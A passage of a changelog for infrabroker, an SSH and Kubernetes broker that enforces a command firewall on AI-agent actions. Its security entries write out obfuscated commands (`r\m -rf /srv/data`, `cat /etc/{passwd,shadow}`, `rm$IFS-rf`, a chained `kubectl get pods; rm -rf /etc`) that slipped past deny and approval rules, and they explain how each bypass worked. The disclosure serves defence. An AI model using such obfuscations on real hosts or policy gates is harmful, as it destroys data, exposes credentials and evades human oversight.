  globs, unquoted backslash escapes, a leading word containing `=` (sudo would
  read it as an environment assignment) and shell-only builtins (`cd`, `umask`,
  … — no binary for sudo to exec). Capability is identical either way; only the
  executed form differs.

  **Host-side action required if you wrote per-command sudoers rules for the
  wrapped form.** A rule like
  `deploy ALL=(root) NOPASSWD: /bin/sh -c systemctl\ restart\ nginx.service`
  stops matching for that (now direct) command and sudo falls back to asking for
  a password — rewrite it as
  `deploy ALL=(root) NOPASSWD: /usr/bin/systemctl restart nginx.service`.
  Rules for compound commands are unaffected, and `NOPASSWD: ALL` deployments
  need no change. Note the *documented* restricted rules could never match the
  wrapped form in the first place (#305), so hand-crafted ones are the only
  affected case.
- **Working sudoers guidance for both elevation forms (#305)** — the sudo
  sections of `deploy/sshd_config.snippet` and `docs/ARCHITECTURE.md` recommended
  rules (`NOPASSWD: /usr/bin/systemctl, …`) that could never match what the broker
  executes, leaving `NOPASSWD: ALL` as the only rule that worked. They now show
  verified rules for the direct and wrapped forms, and the argument-matching
  pitfalls: wildcards are an escalation (`sh -c *` ≡ `NOPASSWD: ALL`), double
  quotes do not group arguments in a `Cmnd`, `\|` is a syntax error that
  invalidates the file, and an unescaped `#` truncates a rule silently.

### Fixed
- **OPERATIONS sealed-session docs: require_approval never unlocks session exec (#339)** —
  the constraints list implied approval would eventually yield an envelope on a
  sealed session. Sealed sessions permanently refuse `require_approval`; use
  oneshot `ssh_execute` (waivers still work by clearing the gate first).

- **install.sh post-install no longer teaches obsolete empty `_default` callers (#338)** —
  since v2.0.0 a non-empty `callers` table is already default-deny without
  `"_default": {"allowed_groups": []}`; the checklist now says so.

- **OPERATIONS/CONTAINERS list `infrabroker-shim` in the release inventory (#335)** —
  `make dist` and the goreleaser archive already ship the sealed-exec host
  verifier; the install list and image/archive note omitted it (approval-bridge
  was the only archive-only extra named).

- **THREAT_MODEL actors table no longer calls the signer "stateless" (#337)** —
  grants, freezes, rate buckets, and optional `state_db` contradict that claim.
  The row now describes minimal in-process state and points at gap #5 / HA.md.

- **SECURITY.md gap #1 scope names sealed exec as the opt-in mitigation (#336)** —
  the by-design list still claimed host-enforced session force-command was
  absent entirely. It now notes default broker-preflighted sessions and that
  `sealed_exec` closes the gap for opted-in hosts.

- **File-transfer paths with whitespace/controls are refused before audit (#331)** —
  `ssh_put_file` / `ssh_get_file` encoded `path=<path> bytes=… sha256=…` into the
  space-separated audit `Command` stream while only rejecting NULs and newlines.
  A path containing spaces could splice forged tokens. Paths now pass the same
  `HasUnsafeTokenChar` gate used on identity fields.

- **ARCHITECTURE Multi-CA section documents the `agent` CA backend (#333)** —
  the section still framed custody as PEM or AKV only and claimed Ed25519
  worked only in local PEM mode. It now lists `pem` / `akv` / `agent` and notes
  that Ed25519 is available via PEM and ssh-agent (not AKV).

- **OPERATIONS emergency envelope-key runbook states the real blast radius (#334)** —
  the text claimed a leaked envelope private key could only mint envelopes for
  commands the signer's policy would already have allowed. The shim does not
  re-check policy; a leaked seed authorises any command on hosts that still pin
  the compromised public key. The runbook now treats the seed as CA-adjacent:
  no dual-key overlap, rotate immediately, kill open sealed sessions.

- **SECURITY.md supported-versions table tracks the current major (#332)** —
  the policy still said only the latest `1.x` on `main` received security fixes
  after the project had already shipped `3.x`. It now states that only the latest
  release on `main` (current major) is supported.

- **Approve-and-learn no longer mints a durable waiver after freeze (#330)** —
  `#224` serialised admin grant create with freeze under `writeMu` and refused
  grants for frozen subjects; the learn path (`maybeLearnWaiver`) did not, so a
  concurrent freeze could revoke grants and still leave a learn-minted
  `waive_approval` that re-suppressed `require_approval` the moment the subject
  was unfrozen. Learn now takes the same lock, skips (and audits) when the
  caller or end-user is frozen, and covers both the SSH and k8s issuance
  branches.

- **In-conversation approvals work again on the current MCP protocol (#318)** —
  the `github.com/modelcontextprotocol/go-sdk` v1.7.0 bump brought protocol
  version 2026-07-28, where SEP-2322 forbids a server from sending
  `elicitation/create` while it is serving a `tools/call`. The #118 approval
  prompt did exactly that, so against any client on the current protocol a
  `require_approval` command returned a tool error instead of asking the human —
  and the repository's test suite went red. The prompt is now returned as an
  `inputRequests` entry on the tool result and the client re-calls the tool with
  the answer, which is the SEP-2322 flow; clients still on an older protocol
  version keep seeing an ordinary server-initiated elicitation (the SDK's server
  middleware bridges them), so nothing changes for the human at either end. The
  gate itself is unchanged: only an explicit accept with `approve=true` approves,
  and the `approval_granted` record still commits before the command runs (#280).
- **Control plane no longer hides `allow_file_transfer` (#315)** — when a broker
  reached the signer THROUGH the control plane, `GET /v1/hosts` rebuilt each host
  entry without the `allow_file_transfer` capability flag, so every host came back
  as `file_transfer=false`. `ssh_list_servers` then reported the capability as
  unavailable and the `ssh_put_file` / `ssh_get_file` tool descriptions tell the
  model not to attempt a transfer on such a host — making an operator-enabled
  capability unusable in the control-plane topology while it worked against a
  direct signer. The flag is now forwarded like `allow_sudo` / `allow_pty`. No
  authorization change: the signer always enforced `allow_file_transfer` at
  `/v1/sign`, so the previous behaviour failed closed.

### Security
- **A sealed host's `sshd_config` must not set `ForceCommand` (#291)** — newly
  documented, not a code change: when both are present OpenSSH prefers the
  CONFIGURED command over the certificate's (`options.adm_forced_command` is
  checked before `auth_opts->force_command` in `session.c`'s `do_exec`), so a
  global or `Match` `ForceCommand` on a sealed host means the shim never runs and
  the signed envelope is handed to that program in `$SSH_ORIGINAL_COMMAND` —
  sealing defeated silently. `install-shim.sh --check` now probes it with
  `sshd -T`, `deploy/sshd_config.snippet` and `docs/THREAT_MODEL.md` call it out,
  and with `LogLevel VERBOSE` sshd itself distinguishes
  `forced-command (key-option)` from `(config)`.
- **broker-ctl: a relative cert/key/ca in the client config resolves against that
  file, not the CWD (#320)** — `cmd/broker-ctl/clientconfig.go` deliberately keeps
  the current working directory out of the client-config search order so a planted
  file cannot redirect this privileged CLI's mTLS endpoint and CA trust anchor, and
  it already rebased the built-in `./pki/*` default onto the config file's
  directory. A relative path written IN the file skipped that rebase and resolved
  against the CWD, so running `broker-ctl` from a directory holding an unrelated
  `pki/` took the admin client cert/key and the CA trust anchor from there —
  letting a local file plant get the CLI to trust a spoofed signer / control plane
  (answering `policy add`, `grant`, `approval allow`) or present an
  attacker-chosen identity. Relative file values are now rebased the same way.
  **Behaviour change**, narrow: only a RELATIVE cert/key/ca inside a loaded config
  file moves — it now resolves next to that file instead of next to the CWD.
  Absolute paths, `BROKER_CTL_*` env vars, explicit flags, and the no-config-file
  lab fallback are unchanged. Prefer absolute paths, as `broker-ctl.example.json`
  shows.
- **Command policy: reject unquoted backslash escapes (#308)** — the last decode
  gap of the bypass class closed by #277 (quoting/encoding) and v3.0.1's
  GHSA-937v-rmqp-j3hx (glob/brace/tilde). The AI-action firewall decided a host's
  `command_policy` against a form of the command in which an UNQUOTED backslash
  was kept LITERAL, while the target host's `$SHELL -c` (and the sealed-exec
  shim) consume it as an escape. An obfuscated command therefore dodged a `deny`
  / `require_approval` rule the executed command would hit — `r\m -rf /srv/data`
  was matched as `r\m …` but runs as `rm -rf /srv/data`, and `cat /etc/sha\dow`
  dodged an `/etc/shadow` deny. Such a word is now rejected fail-closed with an
  actionable error ("quote it or use an explicit value"), the same treatment
  glob/brace/tilde got in v3.0.1. Only hosts with an active `command_policy` are
  affected, and only unquoted backslashes: `'a\b'`, `"a\b"`, `"a\$b"` and
  `$'a\tb'` decode exactly as the shell decodes them and keep working — quote the
  word to keep using one. The elevation path already refused these (#306).

### Documentation
- **Action budgets under replication: the degradation is now stated, and decided
  (#295, #297)** — both budget layers (`sign_rate_limit_per_min` on the signer,
  `rate_limit_per_min` + novelty baselines on the control plane) are per process,
  so N replicas admit up to N× the configured cap and baselines split-brain. That
  is now written where an operator reads it (`docs/OPERATIONS.md` § Action
  budgets), with sizing guidance, instead of only in the HA design study — and
  recorded as a **decision**: budgets are a detection layer, containment is the
  signer's command policy and the approval gate, which are config-derived and
  therefore identical on every replica. `docs/HA.md` gains the reasoning, the
  facets that were not obvious (an approved-and-learned anomaly stays novel on the
  other N−1 replicas; the blocked-attempt counting that makes a flood non-evasive
  is also per process), the constraint that `agent` (ssh-agent) CA custody is
  host-local and does not replicate the way `akv` does, and a quantified answer on
  certificate serials (64-bit random, collision probability below 1e-6 up to ~6.1M
  certificates; a collision would make `--serial` ambiguous rather than break
  correlation, and replication does not change the math).

  Three stale claims fixed along the way: `docs/ARCHITECTURE.md`'s component map
  said the signer holds **no** state (it holds grants, freezes and rate buckets),
  `docs/OPERATIONS.md` repeated "the signer stays stateless", and THREAT_MODEL
  gap #5 enumerated only broker and control-plane replicas. `docs/HA.md` is now
  linked from the README documentation table.
- **The `agent` CA custody backend now appears everywhere custody is described
  (#325)** — the sweep #160 and #316 should have had. `docs/reference/config.md`
  (generated from the Go doc comments on `signer.json`'s and `config.json`'s
  `ca_key`) still described custody as `pem` or `akv`, so the anti-drift
  reference republished the omission on every build; `docs/OPERATIONS.md` §8 said
  the same while §4 of the same document documented ssh-agent custody, and
  `deploy/install.sh`'s header (printed by `--help`) and `deploy/README.md`'s
  production checklist had not been updated either. All of them now name the
  three backends and point at the comparison table.
- **deploy/: the `agent` CA custody backend is offered where operators choose
  (#316)** — `deploy/README.md` has documented all three backends since #122, but
  the checklist `deploy/install.sh` PRINTS after an install, and the header of
  `deploy/systemd/infrabroker-signer.service`, still presented the choice as
  `akv` or `pem`. An operator following the printed checklist concluded the
  hardware-backed production option (YubiKey PIV / SoftHSM / TPM via ssh-agent)
  did not exist. Both now list `agent` and point at the README's comparison
  table, and the unit records what that backend needs from the sandbox: the
  agent socket is the signing capability, so guard its permissions and keep it
  out of `/tmp` (`PrivateTmp=yes` replaces that with a private empty tree) —
  e.g. `/run/infrabroker/ssh-agent.sock`.

### Internal
- **Annotate the intentional SSH remote-exec sink** — `internal/ssh/run.go` carries
  a CodeQL suppression + rationale for `go/command-injection`: the command reaching
  `session.Run` is signer-authorised (one-shot force-command / session
  `command_policy`), the glob/brace/tilde bypass class was closed in v3.0.1
  (GHSA-937v-rmqp-j3hx), and that cross-package mitigation is invisible to the
  dataflow query. No behaviour change.
- **Dependency bumps** — `actions/setup-go` and `actions/setup-python` to v7;
  `modernc.org/sqlite` patch; `github.com/modelcontextprotocol/go-sdk` (the latter
  required the SEP-2322 in-conversation approval fix above).
- **Docs hygiene** — USAGE documents thirteen MCP tools (not seven); ARCHITECTURE
  documents the unresolvable-expansion rejection class in `shell_parse`;
  `release.yml` no longer hard-codes the installer tarball's binary count.

## [v3.0.1] - 2026-07-16

Security patch. Closes a command-policy bypass (GHSA-937v-rmqp-j3hx, found via
CodeQL + adversarial review) where a shell glob / brace / tilde metacharacter let
an obfuscated command dodge a `deny` / `require_approval` rule the executed
command would hit — the same class as #211/#277, left open for glob/brace/tilde.
Upgrade recommended; no config changes required.

### Security
- **Command policy: reject unresolved shell-expansion metacharacters (glob / brace
  / tilde) — GHSA-937v-rmqp-j3hx** — the AI-action firewall decided a host's `command_policy` against a
  form of the command in which pathname globs (`* ? [ ]`), brace expansion
  (`{a,b}`) and a leading tilde (`~`) were kept LITERAL, while the target host's
  `$SHELL -c` (and the sealed-exec shim) expand them at run time. An obfuscated
  command therefore dodged a `deny` / `require_approval` rule the executed command
  would hit — e.g. `/bin/r[m] -rf /data` globs back to `/bin/rm -rf /data` past an
  `rm` deny, and `cat /etc/{passwd,shadow}` brace-expands to read `/etc/shadow`
  past a `/etc/shadow` deny. This is the same class as the quoting/`$IFS`/encoding
  obfuscation closed in #211/#277, left open for glob/brace/tilde. With
  `shell_parse` on (the default), a command word carrying such an UNQUOTED
  metacharacter is now rejected fail-closed before matching; quoted metacharacters
  (`'...'`, `"..."`, `$'...'`) do not expand and are unaffected, and literal
  commands are unchanged. **Note:** a host that opted out with `"shell_parse":
  false` keeps the legacy raw-string matching and remains exposed to this class —
  do not use `shell_parse: false` on hosts with `deny`/`require_approval` rules.
  Allowlist-mode hosts were never bypassable (a glob fails the allow match,
  fail-closed).

## [v3.0.0] - 2026-07-16

The major that closes both host-enforcement gaps in the threat model. Session
`exec` filtering can now be enforced by the target host itself — "sealed exec",
opt-in per host: the session certificate is pinned to a verifying shim that runs
only signer-signed per-command envelopes — and the signer can re-validate the end
user's OIDC identity instead of trusting the broker's assertion. A compromised
broker can therefore neither skip the per-command preflight nor forge who an
action is attributed to. Alongside that: the three frontends collapse into one
`infrabroker` binary with transport subcommands, `infrabroker init` brings up a
working local install in one command, and the audit chain gets a round of
durability and ordering fixes. **Upgrade note (BREAKING):** an active
`command_policy` now parses commands as POSIX sh before evaluating them
(`shell_parse` defaults to on), so an allowlist finally covers chained commands
such as `kubectl get pods; rm -rf /etc` — hosts whose policies were passing
compound commands through unparsed will see new denials; set `"shell_parse":
false` on a policy to restore the legacy raw-string matching.

### Changed
- **Command policies parse commands by default (`shell_parse` on) (#211)** —
  **BREAKING.** An active `command_policy` (allowlist / denylist /
  require_approval) now parses the command as POSIX sh before evaluation unless
  you explicitly set `"shell_parse": false`. Previously parsing was opt-in
  (`shell_parse` defaulted to `false`) and `Decide()` matched the command as a
  whole string, so an allowlist entry like `^kubectl get ` — matched as a
  substring — let a chained command such as `kubectl get pods; rm -rf /etc` ride
  past the firewall (the entire line is baked into the one-shot `force-command`,
  so the remote shell ran both). With parsing on, each simple command in a
  chain/pipe is checked independently and dangerous nodes (command/process
  substitution, arithmetic, file redirects, environment mutations) are rejected,
  so the compound command is denied. **Impact:** hosts with a command policy that
  passed compound commands through unparsed will now have each stage checked and
  may see new denials — restore the legacy raw-string matching per policy with
  `"shell_parse": false`. Hosts without a command policy are unaffected. The
  field is now a three-state pointer (absent = on); `broker-ctl host
  --shell-parse=false` authors the opt-out.
- **Unified `infrabroker` binary with transport subcommands (#180)** — the three
  broker frontends are now one binary with the transport as a subcommand:
  `infrabroker serve-http` (HTTP+mTLS one-shot), `serve-mcp` (stdio MCP), and
  `serve-mcp-http` (MCP over HTTP+OAuth). The legacy `broker`, `mcp-broker` and
  `mcp-broker-http` binaries remain as thin **deprecated wrappers** over the same
  subcommands — identical flags and behaviour — so existing MCP-client configs,
  systemd units, container entrypoint and scripts keep working unchanged; prefer
  `infrabroker serve-*` going forward. No security-semantics change (same engine,
  config, and per-transport defaults); shared boot wiring now lives in
  `internal/brokermain`.

### Added
- **Sealed exec: host-enforced session commands (#144)** — session `exec`
  filtering can now be enforced by the *target host* instead of the broker,
  closing THREAT_MODEL gap #1 for hosts that opt in. Set `"sealed_exec": true` on
  a host in `signer.json` and point the new `envelope_key` at a dedicated Ed25519
  seed (not the SSH CA): that host's session certificate then carries
  `force-command=infrabroker-shim`, and at the per-command preflight the signer
  already performs, it signs an envelope `{nonce, host, command, expiry}`. The
  broker sends the envelope as the SSH channel command, and the new static
  `infrabroker-shim` binary on the host runs the inner command only if it verifies
  against a pinned public key (`/etc/infrabroker/envelope.pub` — the signer logs
  the value to pin at startup), is bound to *that* host, has not expired, and its
  nonce has not been used. A broker that skips the preflight therefore holds
  nothing the host will run — per-command authorization that survives broker
  compromise. The sudo prefix travels *inside* the signed envelope, so the shim
  (not the broker) applies it, and the host name is carried in the `force-command`
  itself so the shim takes its identity from the signer-signed certificate rather
  than anything the broker controls. On a sealed host every certificate is pinned —
  including bastion-role certs — so no role yields an unpinned cert.
  Sealed hosts are restricted to `mode=exec` (shell/pty are not envelope-verifiable
  and are rejected), commands run via `/bin/sh -c` rather than the login shell, and
  turning the flag on does not seal sessions that are already open (close them
  after flipping it). The flag is off by default, non-sealed hosts are byte-for-byte
  unchanged, and the signer refuses to start if a host sets `sealed_exec` without an
  `envelope_key`. Remote topology only — it exists to survive broker compromise,
  which presupposes broker != signer. **Deploying the shim, the pinned key and the
  nonce store to hosts is not yet automated** (tracked in #291).
- **`infrabroker init` — one-command local setup (#136)** — generates the local
  PKI (SSH CA, broker↔signer mTLS pair, audit seeds — pure Go, no
  ssh-keygen/openssl) and writes a custody-separated two-service config
  (`signer.json` holding the SSH CA + a default-deny starter policy, and a
  remote-mode broker `config.json` holding no CA key), wired with the correct
  default-deny `callers`/groups so the local broker is authorised. `--import-ssh-config`
  imports hosts from `~/.ssh/config` (`ssh -G` canonicalisation + host keys from
  known_hosts with an ssh-keyscan TOFU fallback); `--register-mcp` registers the
  stdio server with Claude Code (`claude mcp add`). Refuses to clobber an existing
  setup without `--force`, and prints the per-host sshd enrolment snippet.
- **Audit-log export to WORM / SIEM — documented sidecar pattern (#139)** — the
  signed, hash-chained audit JSONL can now be shipped off-host with a standard log
  shipper as a **sidecar**: a new OPERATIONS section ("Exporting the audit log to
  WORM / SIEM") plus a ready-to-adapt `deploy/vector.example.toml` cover shipping to
  **S3 Object Lock** (immutable, authoritative — the exported copy still passes
  `broker-ctl audit verify --all`) and to **syslog / Loki** for SIEM search and
  alerting. infrabroker does not push logs itself, so a slow or unreachable SIEM
  never blocks an action; secrets are already redacted before an entry is signed.
- **Approval-bridge four-eyes via `--identity-map` (#214)** — the control plane's
  self-approval guard compares the request's originator against the *bridge's*
  approver CN, which never collides, so a human who both originated a request and
  clicked **Approve** in chat could self-approve through the bridge. Point
  `approval-bridge --identity-map` (or `BRIDGE_IDENTITY_MAP`) at a JSON
  `{platform_user_id: end_user_identity}` map and the bridge now refuses an
  approval whose clicker maps to the request's originating `end_user`. The guard
  fails open — an unmapped clicker or a request without an `end_user` is relayed
  as before — so it is a strict, opt-in improvement; without the map the bridge
  behaves exactly as it did. See docs/OPERATIONS.md and docs/THREAT_MODEL.md.
- **`/readyz` readiness probe (#213)** — the monitoring listener now serves
  `/readyz` next to `/healthz`. It returns `503` until the service's main mTLS
  listener is bound and accepting (for the stdio broker: once its engine is up),
  and flips back to `503` during graceful shutdown — so an orchestrator does not
  route traffic to a not-yet-ready or draining instance. `/healthz` stays pure
  liveness (always `200` while the process serves).

### Performance
- **Concurrency & allocation polish (#215)** — three low-severity hot-path
  hygiene fixes: labelled metric increments (`monitor.Vec.With`) are now lock-free
  via a `sync.Map`, so a high-RPS `signRequestsTotal.With(...).Inc()` no longer
  serialises every observation behind one family mutex; the broker evicts stale
  `hostKeyCache` entries on each host refresh, so a rotated host key no longer
  leaves its old (and negative-cached) parse behind forever; and the approval poll
  loop reuses one `time.Ticker` instead of allocating a fresh `time.After` timer
  every 2s.
- **Group-commit the audit-log fsync (#209)** — `Append` held the log mutex across
  the synchronous `fsync`, so every audited action process-wide serialised behind
  one fsync (~1/fsync-latency, ≈100-200/s on a 5-10ms disk) — and with the v2.0.0
  fail-closed audit that fsync sits on the critical path of every request. The
  fsync is now group-committed: appends write and advance the hash chain under the
  lock in strict order, then batch the durability fsync so N concurrent appends
  cost ~one fsync instead of N. Fail-closed durability is unchanged — an append
  still returns success only once its bytes are on disk — and rotation flushes the
  old file before closing it.

### Fixed
- **`infrabroker init` now writes absolute config paths (#271)** — the generated
  `signer.json`/`config.json` embedded PKI/audit paths relative to the init dir
  (`pki/broker.crt`, `audit.log`, …). The broker resolves config paths against
  the process working directory, so once `--register-mcp` (or a hand-written MCP
  client entry) launched `infrabroker serve-mcp -config <abs>/config.json` from
  the client's own CWD — not the init dir — the broker died at startup with
  `open pki/broker.crt: no such file or directory`, leaving the registered server
  dead on arrival. `init` now emits absolute paths (it knows the resolved
  `--dir`), so the configs load regardless of launch CWD. Existing configs are
  unaffected; re-run `infrabroker init --force` to regenerate.
- **Cert expiry now force-closes a busy session (#225)** — the session reaper
  skipped any session with a command in flight *before* checking certificate
  expiry, so a continuously-busy session kept its already-authenticated SSH
  connection (and the expired credential's authority) alive until the command
  returned — up to one command timeout (10 min for exec, 120 s for shell/pty)
  past the certificate's `ValidBefore`, undermining the session cap of #124. Cert
  expiry now closes the session even mid-command, mirroring the kill switch
  (`killMatching`); the busy-spare still applies to idle-TTL and max-lifetime
  reaps (those remain the domain of the #117 kill switch). Exposure past a cert's
  expiry is now bounded to the ~30 s reaper tick instead of a full command
  timeout.
- **Audit log rotation no longer overwrites a same-second segment (#257)** —
  rotated segments were named `<log>.<second-timestamp>`, so two rotations within
  the same second produced the same filename and `os.Rename` silently overwrote
  the earlier segment — destroying its records and breaking the chain. Only
  reachable with a small `max_file_size` or an extreme append rate (production's
  100 MiB rotates far apart), but a latent audit-integrity hole. Rotation now
  appends a `.<n>` disambiguator when the timestamped name already exists, and
  segment discovery recognises it; plain timestamps stay backward-compatible.
- **`audit verify --all` orders same-second segments numerically (#272)** —
  completing #257: discovery sorted segments with `sort.Strings`, which orders the
  `.<n>` disambiguator lexicographically (`.10` before `.2`). Once ten or more
  segments landed in one second, `VerifySegments` checked cross-segment linkage in
  the wrong order and falsely reported the intact chain as broken. Discovery now
  orders by `(timestamp, numeric n)`. Fail-safe (a false positive only; it could
  never mask tampering) and, like #257, only reachable with a small
  `max_file_size` or an extreme append rate.
- **Audit chain survives a crash at the rotation boundary (#279)** — `maybeRotate`
  renames the old segment and creates an empty active file, carrying the chain
  forward only via the in-memory `prev_hash`. A hard crash (power loss) after the
  rename but before the triggering record landed left an empty active file; on
  restart `restoreChain` re-seeded at genesis (`prev_hash=""`) and ignored the
  rotated segments, so the next entry broke cross-segment linkage and
  `verify --all` falsely reported the chain corrupt. `restoreChain` now seeds
  `prev_hash` from the newest rotated segment when the active file is empty or
  absent. Fail-safe (a false positive only) and a narrow crash window.
- **In-conversation approvals are now fully audited (#280)** — with
  `approval_via_elicitation`, a human's **decline** was returned to the agent
  with no audit record (indistinguishable from the agent giving up), and an
  **approved** execution logged plain `executed` — identical to a non-gated one.
  The broker now records an `approval_granted` entry (before execution, so the
  decision is durable even if the command later fails) and an `approval_declined`
  entry, both carrying `approved_via: "elicitation"`, and stamps the resulting
  `executed` record with `approved_via` too. A granted approval that cannot be
  durably audited fails closed (the command does not run).

### Security
- **Signer-side re-validation of the end-user OIDC identity (#143)** — the signer
  can now re-validate the end user's bearer token itself instead of trusting the
  `end_user` / `end_user_groups` the broker asserts, closing the documented
  residual of THREAT_MODEL gap #2 (a compromised `mcp-broker-http` frontend
  stamping an arbitrary identity into a certificate `KeyID` and the signed audit
  trail). Opt-in per caller CN via `"require_verified_end_user": true`, paired with
  a new `end_user_oidc` block (issuer/audience/claims mirroring the frontend's
  `oauth`): the HTTP frontend forwards the raw bearer over the existing mTLS
  channel and the signer derives `end_user`/groups from the verified JWT (same
  JWKS discovery and signature/iss/aud/exp/nbf/iat/scope checks as the frontend).
  Off by default and fail-closed when on (a gated caller with a missing/invalid
  token, no issuer configured, or an asserted group restriction the signer has no
  `groups_claim` to re-verify, is denied — configure `groups_claim` to mirror the
  frontend when it asserts groups). The token is a secret: it is never logged or
  audited, and the control plane strips it before persisting a pending approval —
  it is held in memory only across an approval wait, so a control-plane restart
  during a pending approval, or a token that ages past `max_token_age` before the
  human decides, makes that one approval fail closed and be re-requested.
- **k8s `extra_resources` identifiers are charset-validated at config load
  (#281)** — an operator's `extra_resources` entry could declare a `resource` or
  `group` containing a space or `/`, which then flowed unvalidated into the
  signer's canonical action string `<verb> <resource[.group]> <ns>/<name>` and
  broke its "provably space/slash-free" anti-mismatch guarantee (fail-closed in
  effect — a corrupted policy key, not a privilege gain). `k8s.Resources` now
  rejects a `resource` that is not an RFC 1123 label or a `group` that is not an
  RFC 1123 subdomain, so the canonical stays well-formed by construction.
- **Command policy matches the decoded command, closing a deny/approval bypass
  via shell quoting (#277)** — the firewall parsed each command but matched the
  deny/`require_approval`/allow regexes against its *quote-preserving* printed
  form. Since the target shell strips quoting at exec time, a caller could wrap
  the command name to dodge a rule the executed command would hit: on a denylist
  host `'rm' -rf …`, `r"m" -rf …`, `$'\x72\x6d' -rf …`, `rm$IFS-rf …` and
  `LD_PRELOAD=… rm -rf …` all rode past a `^rm ` deny, and `'reboot'` ran with no
  approval past a `^reboot` `require_approval`. Each simple command is now matched
  against its **decoded literal** (quoting/encoding removed), and a command word
  whose value the policy cannot know statically — a parameter/command/arithmetic
  expansion (`$IFS`, `$(…)`) or an inline env assignment — is rejected
  fail-closed. **Impact:** denylist/`require_approval`/allowlist hosts whose
  policies relied on quoting or an unquoted `$VAR`/env-prefix in a command may see
  new denials (the safe direction); allowlist hosts were already fail-closed. A
  legitimately quoted command that decodes to an allowed form is still allowed.
- **Freezes are durable against power loss, not just an app crash (#210)** — the
  state DB runs `synchronous=NORMAL`, which fsyncs only at a WAL checkpoint, so a
  committed freeze whose frames were not yet checkpointed was lost on power loss /
  kernel panic before the auto-checkpoint — and a lost freeze fails **open** (the
  blocked subject regains access on restart). A freeze `Add`/`Remove` now forces a
  full WAL checkpoint (fsync of the WAL and the DB) before returning success, so a
  freeze that the API acknowledged survives power loss. Grants and approve-and-learn
  waivers stay `NORMAL` — a lost widening fails safe.
- **Audit entries are bounded so a redaction-expanded record can't brick startup
  (#278)** — redaction runs on every entry and *expands* free-text (`AUTH=a` →
  `AUTH=[REDACTED:env-assignment]`), while the command was bounded only by the
  64 KiB request body. A crafted ~63 KiB command of `AUTH=…` tokens inflated the
  serialized entry past the 256 KiB `bufio.Scanner` the readers use; the running
  process kept appending (its chain is in memory), but the **next restart**
  failed — `restoreChain` returned `bufio.ErrTooLong`, and with audit required
  and fail-closed the service refused to boot (a latent, caller-triggered DoS
  that `audit repair` could not fix, since the line is valid JSON). `Append` now
  trims the free-text fields (longest first, with a `...[TRUNCATED]` marker,
  still under the entry signature) to a single-sourced size below the reader
  buffer, so every line the writer emits is always readable.

### Internal
- **Dependency bumps (#289)** — `github.com/coreos/go-oidc/v3` 3.19.0 → 3.20.0 and
  `golang.org/x/crypto` 0.53.0 → 0.54.0 (plus the `x/net`, `x/sys` and `x/text`
  indirects they pull). No behaviour change; both sit on the OIDC/SSH paths, so
  they ride the release rather than a silent bump.
- **Stale binary/feature docs corrected after the frontend unification (#273,
  #274, #275)** — OPERATIONS §1 listed the compiled binaries without
  `approval-bridge`, which `make install` builds and the same document tells
  operators to run; the `initcmd` godoc still claimed `init` did no
  `~/.ssh/config` import or MCP registration, both of which phase 2 added as
  opt-in flags; and the Dockerfile header miscounted the prebuilt binaries.
- **High-availability design study (#145)** — a new `docs/HA.md` maps what actually
  blocks running two replicas: a state inventory across the broker / control-plane
  / signer, the four true blockers (live SSH sessions, the kill-switch freeze set,
  the per-process audit chains, the behavior tracker), the medium items (approvals
  and grants, whose in-memory-map-as-source-of-truth invariant HA has to invert),
  and a minimum viable slice in dependency order. Documentation only — infrabroker
  stays deliberately single-instance, and each blocker is now tracked as its own
  scoped issue under the HA milestone.
- **Sealed exec named as a designed future control (#144, Part A)** — THREAT_MODEL
  gap #1 documents the "sealed exec" mechanism (session `force-command` → a
  signer-signed `{nonce, command, expiry}` envelope → a host-side verifying shim)
  that makes session-`exec` filtering host-enforced and survive a compromised
  broker. Documentation only; the implementation landed as Part B — see the
  sealed-exec entry under Added.
- **broker-ctl HTTP/TLS de-duplication + bounded response reads (#212)** — the
  ~marshal → request → read → status-check → decode block that every `broker-ctl`
  command repeated is now a single `doJSON` helper, and every response read is
  bounded (`io.LimitReader`, 4 MiB) instead of an unbounded `io.ReadAll`, matching
  the internal clients — a hostile or malfunctioning signer/control-plane can no
  longer make the CLI allocate without limit. `broker-ctl` also drops its private
  `buildTLSConfig` for the shared `internal/auth.ClientTLSConfig`, which pins
  **TLS 1.3** as the client minimum (the old copy set none). No command behaviour
  or output changes.

## [v2.1.0] - 2026-07-10

Correctness and hardening follow-up to the v2.0.0 secure-by-default major: the
kill switch now interrupts a busy PTY session and covers a frozen forwarder's own
CN and `/v1/clusters`; the Kubernetes path audits dry-runs and stops leaking the
API-server address; session recording is observable and can be made strict; and
config-loading, CA-custody preflight, and revocation-poll observability are all
tightened. **Upgrade note:** the control-plane four-eyes audit is now fail-closed
by default (`audit_fail_mode=closed`), completing the audit flip v2.0.0 left out —
set `audit_fail_mode=open` to keep the previous log-and-continue behaviour.

### Performance
- **Coalesce the per-connection host-table refetch (remote mode) (#208)** — every
  one-shot `Execute`/`OpenSession` in remote mode did a synchronous `GET /v1/hosts`
  and reparsed the whole host table before signing, so a single `ssh_execute` to a
  direct host cost **two** signer round-trips on top of the per-hop `POST /v1/sign`.
  The refetch is now coalesced with a short freshness TTL (~3s); the 5-minute
  background poller keeps the table fresh and `/v1/sign` is the authoritative gate,
  so under sustained load `Execute` issues one signer round-trip in the common
  case. Session-exec preflight still refetches uncoalesced, so a host-connectivity
  change is caught promptly.

### Security
- **Secure-by-default: warn on allow-all RBAC and ignore `self_approve` on
  `_default` (#207)** — two config foot-guns. An empty `callers` table means
  allow-all (the one genuine fail-open RBAC config) but only the opt-in
  `broker-ctl doctor --security` flagged it; the signer now logs a clear allow-all
  warning at boot. And `callers._default.self_approve: true` used to waive
  four-eyes for *every* unlisted CN through `_default` inheritance —
  `self_approve` is now honoured only on an explicit CN.
- **Session recording is observable, can be strict, and the recorder race is
  fixed (#206)** — interactive-session recording write failures were silently
  discarded with no signal, so recording (a potential compliance control) could
  fail open unnoticed; separately, the recorder was wired onto the session *after*
  it was published, a small data race with a concurrent kill/shutdown. Write
  failures now increment `recording_write_errors_total`; a new
  `session_recording_strict` mode aborts the session on any recording failure
  (open or write) instead of tolerating it; and the recorder is attached before
  the session is published (`go test -race`-clean).
- **Control-plane four-eyes audit is fail-closed by default (#205)** — the control
  plane had no `audit_fail_mode`: it logged-and-continued, so if its audit disk
  filled a human could approve, the certificate still issued, and the *who
  approved* record survived only on stderr — inconsistent with the signer's
  fail-closed audit (#184). The approval decision and the grant that hands out a
  certificate/token are now gated: with `audit_fail_mode=closed` (the default) an
  approval whose audit append fails is rejected (503) rather than granted; set
  `audit_fail_mode=open` to keep the previous log-and-continue behaviour.
- **k8s dry-runs are audited and transport errors hide the API server (#204)** —
  the Kubernetes path had two gaps: a dry-run returned its policy decision without
